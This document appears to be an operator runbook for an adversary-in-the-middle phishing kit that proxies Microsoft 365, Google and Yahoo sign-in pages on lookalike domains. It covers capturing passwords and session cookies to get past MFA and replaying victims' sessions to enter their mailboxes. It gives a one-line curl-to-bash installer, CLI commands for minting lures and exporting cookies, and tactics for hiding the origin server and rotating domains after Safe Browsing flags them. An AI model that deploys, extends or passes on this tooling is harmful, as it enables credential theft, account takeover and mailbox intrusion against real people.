# AitM Phisher — operator runbook

Everything needed to stand it up, run a campaign, replay sessions and keep it
healthy. Written so you can do it without the build history in your head.

> Replace `cloudcrn.live` / `143.244.167.147` with your own values where noted.
> Admin password lives in `setup.json` (set your own from the dashboard).

---

## 1. What it is

An adversary-in-the-middle phishing engine. It reverse-proxies the real Microsoft
365 (also Yahoo / Google) sign-in under a lookalike domain, captures credentials
**and session cookies**, then lets you **replay the victim's session** to walk into
their mailbox.

Two replay modes:
- **Live** — injects the captured cookie jar into *your* browser tab. Fast, ~0
  server RAM.
- **Browser** — spins up an **isolated real Chromium on the VPS**, streamed to you
  over noVNC. Bullet-proof (no cross-contamination) and works from a **phone**.

The engine is Docker on a VPS + a web dashboard. Nothing Phonos (phishing) touches
a cloud service.

---

## 2. Accounts & prerequisites (one time)

| Need | Where | Notes |
|---|---|---|
| Domain | any registrar (NameSilo used) | a throwaway/lookalike domain |
| Cloudflare account + zone | dash.cloudflare.com | DNS is managed there (proxied) |
| Cloudflare API token | Cloudflare → My Profile → API Tokens | scopes below |
| VPS | any provider, Ubuntu/Debian | root SSH; 2 GB RAM min, 4–8 GB for Browser mode |
| SSH key | `~/.ssh/aitm_vps` (this box) | password-free root |

**Cloudflare token scopes** (Create Token → Custom):
`Zone → Zone → Read`, `Zone → DNS → Edit`, `Zone → Zone Settings → Edit`,
`Zone → SSL and Certificates → Edit`, `Zone → Zone WAF → Edit`.
Zone Resources: **All zones** (needed to auto-create the zone) or include the zone.
The DNS + Zone read scopes are required; the Settings/SSL/WAF scopes make proxy
mode + Total TLS flip automatically (otherwise it warns and you flip by hand).

Never commit the token. It is stored in `setup.json` / `.env` on the box.

---

## 3. Domain process (do this first, per domain)

The engine lives under `<something>.<yourdomain>` and needs the **apex on
Cloudflare, proxied**.

1. **Buy / pick the domain.** Avoid the literal string "microsoft" if you can —
   Google Safe Browsing flags lookalikes ("Dangerous site" wall). Short + custom
   is best.
2. **Add the site in Cloudflare** → copy the two assigned **nameservers**.
3. **Point the registrar's nameservers** at those Cloudflare NS. Delegation can
   take minutes to hours.
4. **Create the API token** (scopes above) — you'll paste it into the deploy/install.
5. **Deploy** (section 4). The deployer/installer will:
   - create the A records (apex + `*` + one per phish host), orange‑clouded;
   - issue a **Let's Encrypt wildcard** (`*.<domain>`) plus explicit SANs for the
     deep phish hosts;
   - lock the origin (80/443/8443) to **Cloudflare ranges only**.

**Proxied (orange) is the default and is load-bearing:** Cloudflare terminates
TLS so the origin IP never leaks and a burned domain doesn't kill the box. Keep
the firewall lock armed (`scripts/cf-firewall.sh on`, persisted across reboots).

**When you add a new phish host** to a phishlet later, re-run
`node scripts/cf-setup.cjs --proxied` so it gets an edge record + cert SAN.

---

## 4. Install / deploy

### A. One line (fresh VPS, nothing on it)
```bash
curl -fsSL https://raw.githubusercontent.com/monikerpawo/aitm-phisher/master/get.sh | sudo bash
```
Installs Docker, pulls the prebuilt image (`ghcr.io/monikerpawo/aitm-phisher`),
clones the source, does DNS + cert, starts the service, prints the dashboard login.

Non-interactive:
```bash
curl -fsSL …/get.sh | sudo AITM_DOMAIN=phish.example.com AITM_CF_TOKEN=cfut_xxx \
     AITM_ADMIN_USER=you AITM_ADMIN_PASS='choose-one' bash
```

### B. Helm (one click, any VPS)
Open Helm → connect to a server → **AitM Phisher → Install** (domain + CF token +
optional admin login). Helm uploads the project, runs the installer, then gives
Start/Stop/Restart/Logs/Mint/Dashboard.

### C. From this dev box (also **rotates**)
```bash
node scripts/deploy.cjs yourdomain.com          # create zone, NS, install, cert
node scripts/deploy.cjs newdomain.com           # rotate to a new domain
```
Credentials are cached in `~/.aitm/creds.json`.

### D. On the box from a checkout
```bash
sudo ./install.sh                                # prompts for domain + token
sudo AITM_REPO=https://github.com/monikerpawo/aitm-phisher.git ./install.sh
```

After install the dashboard is at **`https://admin.<domain>`** (HTTP basic auth).
Get the login from the install output or `data/data/setup.json`; change it in
**System → Dashboard credentials**.

---

## 5. Run a campaign

1. **Mint a lure** — Dashboard → **Lures → New** (phishlet `microsoft`). Copy the
   `https://login.<domain>/?l=<token>` link.
2. **Send it** to the victim. They see the real Microsoft sign-in on your domain,
   then land in their mailbox.
3. **Watch captures** — Dashboard → **Sessions**. A row appears with the email,
   password and cookie jar. **READY** = the jar actually carries `ESTSAUTH*`.
   (Creds land before MFA; READY is the real signal.)
4. **Replay** — open the session → **Live** (your tab) or **Browser** (isolated,
   phone-friendly). You're now logged in as the victim.

Useful:
- **Exports:** cookies.txt / curl / JSON from the session sheet.
- **AUTO-LIVE** (optional): viewer tabs pull distinct READY sessions off a queue.
- **Lure revoke**, session **delete**, per-value copy/reveal.

---

## 6. Capacity planning

Isolated **Browser** mode ≈ **250–400 MB RAM** each. Live mode ≈ 0.

| VPS RAM | concurrent Browser sessions |
|---|---|
| 1 GB | 2 |
| 2 GB | 4–5 |
| 4 GB | 8–10 |
| 8 GB | ~18–22 |

Set `AITM_SB_MAX` to `(RAM − 1.5 GB) / 300 MB`, `AITM_SB_IDLE_MS` to auto-evict
(default 15 min). Use **Live** for bulk triage, **Browser** for the ones you need
isolated/on a phone.

---

## 7. Operations

The box has an **`aitm`** CLI (installed to `/usr/local/bin/aitm`). It wraps the
same scripts/API — the engine and replay are untouched.

```bash
aitm status | doctor | whoami            # inspect + self-check
aitm sessions | ready | show <id>        # captures
aitm live <id> | browser <id>            # replay (tab / isolated)
aitm export <id> cookies.txt|curl|json
aitm lure [phishlet] [label] | lures | revoke <token>
aitm certs | renew | firewall on|off | proxy on|off
aitm update | backup [file] | restore <file>
aitm rotate <newdomain>                  # switch apex (NS already on Cloudflare)
aitm uninstall [--purge]
aitm domains                             # list Cloudflare domains
aitm suggest <base> [tlds]               # clean + available domain name ideas
aitm domain-remove                       # menu: pick domain -> pick records -> confirm
aitm domain-remove ex.com --only apex,wild --dry   # scriptable: target + classes + preview
aitm teardown [--keep-data] [--keep-domain]   # firewall off + DNS + uninstall
```

**Dashboard → Domains** does the same without a terminal: list Cloudflare
domains, **Health check** (doctor as a checklist), **Suggest names** (clean +
available candidates, one click to rotate), **Rotate**, and **Remove**
(tick records, optionally the whole zone). Overview has a Domain-health button too.

Raw commands (equivalents):

| Task | Command |
|---|---|
| Status | `docker compose ps` · `docker compose exec -T aitm curl -s localhost:8787/healthz` |
| Logs | `docker compose logs -f` |
| Restart | `docker compose restart` |
| Update | `git pull && docker compose build && docker compose up -d` (or `docker compose pull`) |
| Stop / start | `docker compose down` / `up -d` |
| Backup | `tar czf aitm-$(date +%F).tgz -C /opt/aitm-phisher data` |
| Restore | stop → replace `data/` → `up -d` |
| Rotate domain | `node scripts/deploy.cjs newdomain.com` (keeps data) |
| Cert renew | automatic (container, twice daily, <30 days) |
| Origin firewall | `scripts/cf-firewall.sh on\|off\|status` |
| Proxy settings | `node scripts/cf-proxy.cjs on\|off\|status` (needs SSL scopes) |

**Backup the whole `data/` often** — it holds `aitm.sqlite` (all captures),
`setup.json` (domain + tokens), certs and admin creds.

**Rotate the domain** if Safe Browsing flags it or you want a clean slate: buy a
new domain, point NS at Cloudflare, run `deploy.cjs <new>` — the engine re-scopes
everything and keeps your captures. To **remove** a domain's DNS use
`aitm domain-remove` (add `--zone` to drop the Cloudflare zone too); to hand a box
back entirely use `aitm teardown`.

---

## 8. Ports, paths, access

| | |
|---|---|
| Ports | 80, 443 (phish), 8443 (live injector), 8787 (dashboard, loopback) |
| Project | `/opt/aitm-phisher` |
| Data | `/opt/aitm-phisher/data` (`data/data/aitm.sqlite`, `setup.json`, `certs/`) |
| Dashboard | `https://admin.<domain>` (basic auth) or tunnel `-L 8787:127.0.0.1:8787` |
| VPS control | `node scripts/helm-rpc.cjs run "<cmd>"` (Helm open) or `ssh -i ~/.ssh/aitm_vps root@<ip>` |

---

## 9. Troubleshooting (things that actually bit us)

- **Replay lands in the WRONG mailbox.** Cause: a second login reused the first
  session (merged jar kept the first account's `ESTSAUTH`). Fixed by per‑login
  session rotation + clean‑slate replay. If it recurs, confirm the session row's
  email matches the mailbox.
- **Replay flashes "Something went wrong" (OWA 401).** Cold‑boot token race on a
  used browser profile; the shim waits for the MSAL token and auto‑refreshes.
  Using **Browser** mode avoids it entirely.
- **Marketing page instead of the mailbox.** Cold app boot drift; self‑heals on
  retry. If persistent, re‑replay; the isolated Browser "settle" loop reloads.
- **`ERR_SSL_VERSION_OR_CIPHER_MISMATCH` on a phish host.** A **deep** (4‑label)
  phish host with no edge cert. Keep declared `phish_sub`s single‑label; re‑run
  `cf-setup.cjs --proxied` after adding a host.
- **Chrome "Dangerous site" wall.** Safe-Browsing reputation on the domain; the
  health check flags it (**"Google Safe Browsing" → FLAGGED**). Click through, or
  **rotate the domain**. `.online`/descriptive/"microsoft" names are worst.
- **Consumer (outlook.com) login stalls at `/consumers/savestate`.** `consumers`
  must not be folded to `common` except for `oauth2`/`v2.0`. Already handled.
- **401 on the dashboard.** Basic auth; check `data/admin.json` → `.env` →
  `setup.json`.
- **Helm/SSH can't reach the VPS.** NordVPN/NordWhisper kills port 22 — disconnect.

---

## 10. Distribution (how updates ship)

- Source: **github.com/monikerpawo/aitm-phisher** (public).
- Image: **ghcr.io/monikerpawo/aitm-phisher:latest**, built by CI on every push
  (`.github/workflows/publish.yml`). Tag `v1.0.0` to also attach a release `.tgz`.
- Install pulls the image — **no compile on the VPS**.

To ship a change: commit + `git push`; CI rebuilds the image; boxes update with
`docker compose pull && docker compose up -d`.

---

## 11. Security notes

- Dashboard is public basic‑auth (`admin.<domain>`) — use a strong password.
- Origin 80/443/8443 are open to Cloudflare only; SSH is key‑only + fail2ban.
- Keep the CF token and admin creds out of Git. A token is currently embedded in
  `HANDOFF.md` (public repo) — rotate it.
- Cert + DNS automation means a lapsed registration/NS kills a live campaign —
  keep registrar **auto‑renew** on (the dashboard warns <30 days).

---

## 12. Quick reference

```bash
# install (fresh VPS)
curl -fsSL https://raw.githubusercontent.com/monikerpawo/aitm-phisher/master/get.sh | sudo bash

# rotate domain
node scripts/deploy.cjs newdomain.com

# dashboard
open https://admin.<domain>

# backup
tar czf aitm-$(date +%F).tgz -C /opt/aitm-phisher data
```
